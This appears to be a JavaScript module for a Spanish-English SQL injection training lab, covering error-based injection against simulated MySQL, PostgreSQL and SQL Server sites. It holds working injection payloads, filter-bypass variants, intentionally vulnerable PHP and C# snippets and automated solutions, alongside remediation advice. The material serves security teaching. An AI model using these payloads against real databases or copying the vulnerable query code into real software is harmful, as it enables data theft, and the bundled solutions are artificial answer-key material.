/* Sesión 3 · Inyección basada en errores: el mensaje de la base de datos como canal de salida. */
import { esc, L } from '../util.js';
import { waf403 } from '../kit.js';

const xpath = {
  id: 's03-extractvalue', t: L('MySQL: el error XPath que habla demasiado', 'MySQL: the XPath error that says too much'), kind: 'error', ctx: 'mysql', tool: 'burp', wstg: 'INPV-05', lvl: 2,
  brief: L('El seguimiento de pedidos nunca muestra datos: solo «recibido» o un error. Pero el error se ve entero. La bandera está en ajustes(clave, valor), en la fila cuya clave es «bandera».', 'Order tracking never shows data: only "received" or an error. But the full error is visible. The flag is in ajustes(clave, valor), in the row whose clave is "bandera".'),
  goal: { u: L('Provoca un error XPath que contenga la bandera. Ojo: MySQL recorta el mensaje a 32 caracteres, así que necesitarás dos peticiones. Pega la bandera completa abajo.', 'Trigger an XPath error containing the flag. Note: MySQL truncates the message to 32 characters, so you will need two requests. Paste the full flag below.'), r: L('Un filtro bloquea «extractvalue» y «concat(». Busca otra función y otra forma de concatenar.', 'A filter blocks "extractvalue" and "concat(". Find another function and another way to concatenate.') },
  hints: [L('EXTRACTVALUE(1, ruta) falla si la ruta XPath no es válida, y el mensaje incluye la ruta. Haz que la ruta sea el dato que quieres leer.', 'EXTRACTVALUE(1, path) fails if the XPath is invalid, and the message includes the path. Make the path the data you want.'), L('Empieza la ruta con ~ (0x7e) para que sea inválida desde el primer carácter. Con SUBSTRING(valor,30) lees el resto.', 'Start the path with ~ (0x7e) so it is invalid from the first character. SUBSTRING(valor,30) reads the rest.'), L('UPDATEXML tiene el mismo comportamiento con tres argumentos, y CONCAT_WS concatena con separador.', 'UPDATEXML behaves the same with three arguments, and CONCAT_WS concatenates with a separator.')],
  why: L('Mostrar el error del motor convierte cada mensaje en una respuesta. Algunas funciones evalúan tu subconsulta antes de fallar y copian el resultado en el texto del error.', 'Displaying the engine error turns every message into an answer. Some functions evaluate your subquery before failing and copy the result into the error text.'),
  fix: L('Parametriza, y además apaga display_errors en producción: registra el detalle en el servidor y devuelve al usuario un mensaje genérico con un identificador.', 'Parameterise, and also turn display_errors off in production: log the detail server-side and give the user a generic message with an identifier.'),
  code: { u: `$q = "SELECT estado FROM pedidos WHERE ref = '$ref'";
$db->query($q);              // display_errors = On
echo "Consulta recibida";`, r: `if (preg_match('/extractvalue|concat\\s*\\(/i', $ref)) bloquear();
$q = "SELECT estado FROM pedidos WHERE ref = '$ref'";`, s: '' },
  ref: { u: "ref=' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT valor FROM ajustes WHERE clave='bandera')))-- -\nref=' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT SUBSTRING(valor,30) FROM ajustes WHERE clave='bandera')))-- -", r: "ref=' AND UPDATEXML(1,CONCAT_WS(0x7e,'',(SELECT valor FROM ajustes WHERE clave='bandera')),1)-- -\nref=' AND UPDATEXML(1,CONCAT_WS(0x7e,'',(SELECT SUBSTRING(valor,30) FROM ajustes WHERE clave='bandera')),1)-- -" },
  site: {
    host: 'envios.lab', dbms: 'mysql', title: 'Envíos Rayo', nav: [['/pedido?ref=ER-1001', 'Seguimiento']],
    db: F => ({ tables: [{ name: 'pedidos', cols: 'id INTEGER PRIMARY KEY, ref TEXT, estado TEXT', rows: [[1, 'ER-1001', 'en reparto'], [2, 'ER-1002', 'entregado']] }, { name: 'ajustes', cols: 'id INTEGER PRIMARY KEY, clave TEXT, valor TEXT', rows: [[1, 'moneda', 'EUR'], [2, 'bandera', F]] }] }),
    pages: {
      '/': c => c.redirect('/pedido?ref=ER-1001'),
      '/pedido': c => {
        const ref = c.get('ref') ?? 'ER-1001'; if (c.level === 'r' && /extractvalue|concat\s*\(/i.test(ref)) return waf403(c, 'WAF-941');
        const r = c.q(`SELECT estado FROM pedidos WHERE ref = '${ref}'`); if (!r.ok) return c.page('Pedido', c.dbError(r));
        return c.page('Pedido', '<h1>Consulta recibida</h1><p>Te enviaremos el estado por correo.</p>');
      },
    },
  },
  start: { u: 'GET /pedido?ref=ER-1001 HTTP/1.1', r: 'GET /pedido?ref=ER-1001 HTTP/1.1' },
  solve: {
    u: h => { const f = x => /XPATH syntax error: &#39;~(.*?)&#39;/.exec(h.get('/pedido', { ref: `' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT ${x} FROM ajustes WHERE clave='bandera')))-- -` }).body)[1]; return h.report(f('valor').slice(0, 29) + f('SUBSTRING(valor,30)')); },
    r: h => { const f = x => /XPATH syntax error: &#39;~(.*?)&#39;/.exec(h.get('/pedido', { ref: `' AND UPDATEXML(1,CONCAT_WS(0x7e,'',(SELECT ${x} FROM ajustes WHERE clave='bandera')),1)-- -` }).body)[1]; return h.report(f('valor').slice(0, 29) + f('SUBSTRING(valor,30)')); },
  },
};

const cast = {
  id: 's03-cast', t: L('PostgreSQL: conversión fallida en una cookie', 'PostgreSQL: a failed cast inside a cookie'), kind: 'error', ctx: 'postgres', tool: 'burp', wstg: 'INPV-05', lvl: 2,
  brief: L('La portada registra tu visita con la cookie «seguimiento». El HTML no cambia nunca, pero los avisos de PostgreSQL se escapan. Lee usuarios.clave de «admin».', 'The home page looks up your visit using the "seguimiento" cookie. The HTML never changes, but PostgreSQL warnings leak. Read usuarios.clave for "admin".'),
  goal: { u: L('Haz que PostgreSQL intente convertir la contraseña a entero y la escriba en el error.', 'Make PostgreSQL try to cast the password to an integer and print it in the error.'), r: L('El servidor recorta la cookie a 56 caracteres. Escribe una inyección que quepa.', 'The server truncates the cookie to 56 characters. Write an injection that fits.') },
  hints: [L('Edita la cabecera Cookie en el Repeater. Una comilla ya te enseña la consulta en la línea LINE 1 del aviso.', 'Edit the Cookie header in the Repeater. A single quote already shows you the query in the LINE 1 part of the warning.'), L('CAST((SELECT …) AS int) falla con «invalid input syntax for type integer» y repite el valor. La subconsulta debe devolver una sola fila.', 'CAST((SELECT …) AS int) fails with "invalid input syntax for type integer" and echoes the value. The subquery must return a single row.'), L('PostgreSQL tiene una sintaxis corta: valor::int. Con || no necesitas AND ni comparar nada, y puedes filtrar por id, que es más corto que el login.', 'PostgreSQL has a short form: value::int. With || you need no AND and no comparison, and you can filter by id, which is shorter than the login.')],
  why: L('Las cookies también son entrada del usuario. Una conversión de tipo imposible obliga al motor a citar el valor que no pudo convertir.', 'Cookies are user input too. An impossible cast forces the engine to quote the value it could not convert.'),
  fix: L('Parámetro enlazado para la cookie y errores sin detalle hacia el cliente. Recortar la entrada no arregla nada: solo premia al atacante conciso.', 'Bind the cookie as a parameter and send no error detail to the client. Truncating input fixes nothing: it only rewards a concise attacker.'),
  code: { u: `$t = $_COOKIE['seguimiento'];
pg_query($db, "SELECT id FROM visitas WHERE token = '$t'");`, r: `$t = substr($_COOKIE['seguimiento'], 0, 56);
pg_query($db, "SELECT id FROM visitas WHERE token = '$t'");`, s: '' },
  ref: { u: "Cookie: seguimiento=' AND 1=CAST((SELECT clave FROM usuarios WHERE login='admin') AS int)--", r: "Cookie: seguimiento='||(SELECT clave::int FROM usuarios WHERE id=3)--" },
  site: {
    host: 'museo.lab', dbms: 'postgres', dbName: 'museo', title: 'Museo del Mar', nav: [['/', 'Portada'], ['/horario', 'Horario']],
    db: F => ({ tables: [{ name: 'visitas', cols: 'id INTEGER PRIMARY KEY, token TEXT', rows: [[1, 'v-7731']] }, { name: 'usuarios', cols: 'id INTEGER PRIMARY KEY, login TEXT, clave TEXT', rows: [[1, 'taquilla', 'entrada-5'], [2, 'guia', 'coral-rojo'], [3, 'admin', F]] }] }),
    pages: {
      '/': c => {
        let t = c.cookie('seguimiento'); if (t === undefined) { t = 'v-7731'; c.setCookie('seguimiento', t); } if (c.level === 'r') t = t.slice(0, 56);
        const r = c.q(`SELECT id FROM visitas WHERE token = '${t}'`);
        return c.page('Portada', `${r.ok ? '' : c.dbError(r)}<h1>Museo del Mar</h1><p>Exposición temporal: «Faros del norte».</p>`);
      },
      '/horario': c => c.page('Horario', '<h1>Horario</h1><p>De 10:00 a 19:00. Lunes cerrado.</p>'),
    },
  },
  start: { u: 'GET / HTTP/1.1', r: 'GET / HTTP/1.1' },
  solve: { u: h => h.get('/', {}, { Cookie: "seguimiento=' AND 1=CAST((SELECT clave FROM usuarios WHERE login='admin') AS int)--" }), r: h => h.get('/', {}, { Cookie: "seguimiento='||(SELECT clave::int FROM usuarios WHERE id=3)--" }) },
};

const convert = {
  id: 's03-convert', t: L('SQL Server: CONVERT y conversiones implícitas', 'SQL Server: CONVERT and implicit conversions'), kind: 'error', ctx: 'mssql', tool: 'burp', wstg: 'INPV-05', lvl: 2,
  brief: L('Una aplicación ASP.NET muestra la excepción completa de SqlClient. No sabes el nombre de la tabla ni el de la columna: que te los diga el propio error.', 'An ASP.NET application shows the full SqlClient exception. You know neither the table nor the column name: let the error tell you.'),
  goal: { u: L('Enumera la tabla y la columna a base de errores de conversión y lee la bandera.', 'Enumerate table and column through conversion errors and read the flag.'), r: L('El filtro bloquea CONVERT, CAST y PARSE. SQL Server convierte tipos aunque no se lo pidas.', 'The filter blocks CONVERT, CAST and PARSE. SQL Server converts types even when you do not ask it to.') },
  hints: [L('CONVERT(int, (SELECT TOP 1 …)) falla y el mensaje incluye el texto que no pudo convertir.', 'CONVERT(int, (SELECT TOP 1 …)) fails and the message includes the text it could not convert.'), L('Tablas: SELECT TOP 1 name FROM sysobjects WHERE xtype=\'U\'. Para la siguiente, añade AND name NOT IN (\'la_anterior\').', 'Tables: SELECT TOP 1 name FROM sysobjects WHERE xtype=\'U\'. For the next one add AND name NOT IN (\'previous\').'), L('Compara un número con una subconsulta de texto: 1=(SELECT TOP 1 …). El tipo int tiene prioridad y el motor intenta convertir el texto.', 'Compare a number with a text subquery: 1=(SELECT TOP 1 …). The int type takes precedence, so the engine tries to convert the text.')],
  why: L('En T-SQL, al comparar tipos distintos gana el de mayor prioridad, e int gana a varchar. La conversión implícita falla igual que CONVERT y revela lo mismo.', 'In T-SQL, when types differ the one with higher precedence wins, and int beats varchar. The implicit conversion fails just like CONVERT and reveals the same.'),
  fix: L('SqlParameter con tipo explícito, customErrors activado y un usuario de aplicación sin permisos sobre tablas ajenas.', 'A SqlParameter with an explicit type, customErrors on, and an application login without rights over unrelated tables.'),
  code: { u: `var sql = "SELECT concepto, importe FROM facturas
           WHERE num = " + Request["num"];
var rd = new SqlCommand(sql, cn).ExecuteReader();`, r: `if (Regex.IsMatch(num, "convert|cast|parse", RegexOptions.IgnoreCase))
    throw new HttpException(403, "Bloqueado");`, s: '' },
  ref: { u: "num=1 AND 1=CONVERT(int,(SELECT TOP 1 name FROM sysobjects WHERE xtype='U' AND name NOT IN ('facturas')))\nnum=1 AND 1=CONVERT(int,(SELECT TOP 1 column_name FROM information_schema.columns WHERE table_name='custodia' AND column_name NOT IN ('id')))\nnum=1 AND 1=CONVERT(int,(SELECT TOP 1 sello FROM custodia))", r: 'num=1 AND 1=(SELECT TOP 1 sello FROM custodia)' },
  site: {
    host: 'facturas.lab', dbms: 'mssql', dbName: 'contabilidad', server: 'Microsoft-IIS/10.0', title: 'Portal de Facturas', nav: [['/factura?num=1', 'Factura 1'], ['/factura?num=2', 'Factura 2']],
    db: F => ({ tables: [{ name: 'facturas', cols: 'num INTEGER PRIMARY KEY, concepto TEXT, importe REAL', rows: [[1, 'Mantenimiento anual', 1200], [2, 'Licencias', 560]] }, { name: 'custodia', cols: 'id INTEGER PRIMARY KEY, sello TEXT', rows: [[1, F]] }] }),
    pages: {
      '/': c => c.redirect('/factura?num=1'),
      '/factura': c => {
        const n = c.get('num') ?? '1'; if (c.level === 'r' && /convert|cast|parse/i.test(n)) return waf403(c, 'WAF-942');
        const r = c.q(`SELECT concepto, importe FROM facturas WHERE num = ${n}`); if (!r.ok) return { status: 500, body: c.page('Error', c.dbError(r)) };
        return c.page('Factura', r.rows.length ? `<h1>${esc(r.rows[0][0])}</h1><p>Factura disponible.</p>` : '<h1>Factura no encontrada</h1>');
      },
    },
  },
  start: { u: 'GET /factura?num=1 HTTP/1.1', r: 'GET /factura?num=1 HTTP/1.1' },
  solve: {
    u: h => { h.has(h.get('/factura', { num: "1 AND 1=CONVERT(int,(SELECT TOP 1 name FROM sysobjects WHERE xtype='U' AND name NOT IN ('facturas')))" }), 'custodia'); h.has(h.get('/factura', { num: "1 AND 1=CONVERT(int,(SELECT TOP 1 column_name FROM information_schema.columns WHERE table_name='custodia' AND column_name NOT IN ('id')))" }), 'sello'); return h.get('/factura', { num: '1 AND 1=CONVERT(int,(SELECT TOP 1 sello FROM custodia))' }); },
    r: h => h.get('/factura', { num: '1 AND 1=(SELECT TOP 1 sello FROM custodia)' }),
  },
};

export const SESSION_03 = {
  id: 's03', icon: 'triangle-alert', mins: 60,
  title: L('Errores: el mensaje como canal', 'Errors: the message as a channel'), goal: L('Extrae datos cuando la página no muestra filas, pero sí el error de la base de datos.', 'Extract data when the page shows no rows but does show the database error.'),
  theory: [
    L('Si la página no pinta resultados, UNION no sirve. Pero si el error del motor llega a la pantalla, basta con provocar un fallo que cite el valor que buscas.', 'If the page renders no results, UNION is useless. But if the engine error reaches the screen, you only need to trigger a failure that quotes the value you want.'),
    L('Cada motor tiene su truco: funciones XML en MySQL (EXTRACTVALUE, UPDATEXML), conversiones a entero en PostgreSQL (CAST, ::int) y SQL Server (CONVERT o una simple comparación).', 'Each engine has its trick: XML functions in MySQL (EXTRACTVALUE, UPDATEXML), integer casts in PostgreSQL (CAST, ::int) and SQL Server (CONVERT or a plain comparison).'),
    L('Vigila los límites: MySQL recorta el mensaje XPath a 32 caracteres, y las subconsultas deben devolver una única fila. SUBSTRING, LIMIT y TOP son tus aliados.', 'Watch the limits: MySQL truncates the XPath message to 32 characters, and subqueries must return a single row. SUBSTRING, LIMIT and TOP are your allies.'),
  ],
  wstg: ['INPV-05', 'ERRH-01'], res: ['wstg-sqli', 'ps-blind', 'ps-cheat'],
  steps: [L('Provocar un error y comprobar si se muestra', 'Trigger an error and check whether it is shown'), L('Identificar el motor por el formato del mensaje', 'Identify the engine from the message format'), L('Elegir la función que cita el valor en el error', 'Choose the function that quotes the value in the error'), L('Limitar a una fila y trocear si el mensaje se recorta', 'Limit to one row and slice if the message is truncated'), L('Anotar la fuga de información como hallazgo propio', 'Record the information leak as a finding of its own')],
  ch: [xpath, cast, convert],
};
